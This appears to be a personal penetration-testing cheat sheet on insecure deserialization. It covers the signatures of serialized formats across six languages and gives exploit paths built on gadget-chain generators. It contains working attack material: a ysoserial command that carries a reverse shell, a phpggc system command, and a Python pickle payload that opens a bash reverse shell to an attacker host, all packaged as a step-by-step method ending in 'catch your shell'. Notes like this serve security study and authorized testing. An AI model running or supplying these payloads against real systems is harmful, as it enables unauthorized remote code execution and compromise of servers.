---
tags: [web]
---
# Insecure Deserialization

> The app rebuilds objects from data you control. Crafted serialized data → code execution. High-impact,
> shows up on Java/PHP/.NET/Python/Ruby apps.
> Related: [[Web MOC]] · [[Reverse and Bind Shells]] · [[Public Exploit Research]]

## The mechanism
Serialization turns an object into bytes (to store/transmit); deserialization rebuilds it. If untrusted input
is deserialized, an attacker can craft bytes that, when reconstructed, trigger dangerous "magic" methods
(`__wakeup`, `readObject`, `__reduce__`) — leading to RCE. You don't need the app's source to *smell* it; you
need to recognise the serialized formats.

## Recognise serialized blobs (in cookies, params, hidden fields, APIs)
| Language | Looks like |
|---|---|
| **Java** | Base64 starting `rO0AB...` (raw: bytes `AC ED 00 05`); `.NET` viewstate/BinaryFormatter |
| **PHP** | `O:4:"User":2:{...}` (`a:`, `s:`, `i:` type tags) |
| **Python** | pickle — base64 that decodes to bytes with `c__main__` / `\x80` |
| **.NET** | `ViewState`, `AAEAAAD...` base64, `Json.NET` `$type` |
| **Ruby** | Marshal (`\x04\b`), or YAML with `!ruby/object` |
| **Node** | serialized JS with `_$$ND_FUNC$$_` (node-serialize) |

## Exploit paths
**Java** — the big one. Use **ysoserial** to generate a gadget-chain payload for a library on the classpath:
```bash
java -jar ysoserial.jar CommonsCollections5 'bash -c {echo,<b64 revshell>}|{base64,-d}|bash' | base64 -w0
```
Try gadget chains (`CommonsCollections1-7`, `Groovy1`, `Spring1`, `URLDNS` for detection) until one lands.
Deliver as the cookie/param. Confirm with `URLDNS` (DNS callback) first.

**PHP** — if you can see the class definitions (source/LFI), craft an object whose `__destruct`/`__wakeup`
triggers a sink (file write, `system`). PHPGGC generates chains for known frameworks:
```bash
phpggc Symfony/RCE4 system id
```

**Python (pickle)** — trivial RCE if the app unpickles your input:
```python
import pickle,base64,os
class E:
    def __reduce__(self): return (os.system,("bash -c 'bash -i >& /dev/tcp/LHOST/443 0>&1'",))
print(base64.b64encode(pickle.dumps(E())).decode())
```

**.NET** — **ysoserial.net** (`TypeConfuseDelegate`, `ObjectDataProvider`) for BinaryFormatter/Json.NET/
ViewState (needs machine keys for signed ViewState).

**Node** — `node-serialize` RCE via an IIFE in a `function` value.

## Method
1. Spot the serialized blob → identify language/format.
2. Confirm it's deserialized server-side (a `URLDNS`/DNS-callback gadget proves it without RCE).
3. Generate a gadget-chain payload matching the app's libraries.
4. Deliver in the same field; catch your shell. → [[Reverse and Bind Shells]]

## Pitfalls  #rabbit-hole
- Wrong gadget chain (library not present) → nothing happens. Enumerate the framework/libs; try several chains.
- Signed/encrypted blobs (.NET ViewState with MAC, Rails secret) → need the key first (find it via LFI/leak).
- Deep rabbit hole if the format isn't actually deserialized unsafely — use a DNS-callback gadget to confirm
  *before* investing time.
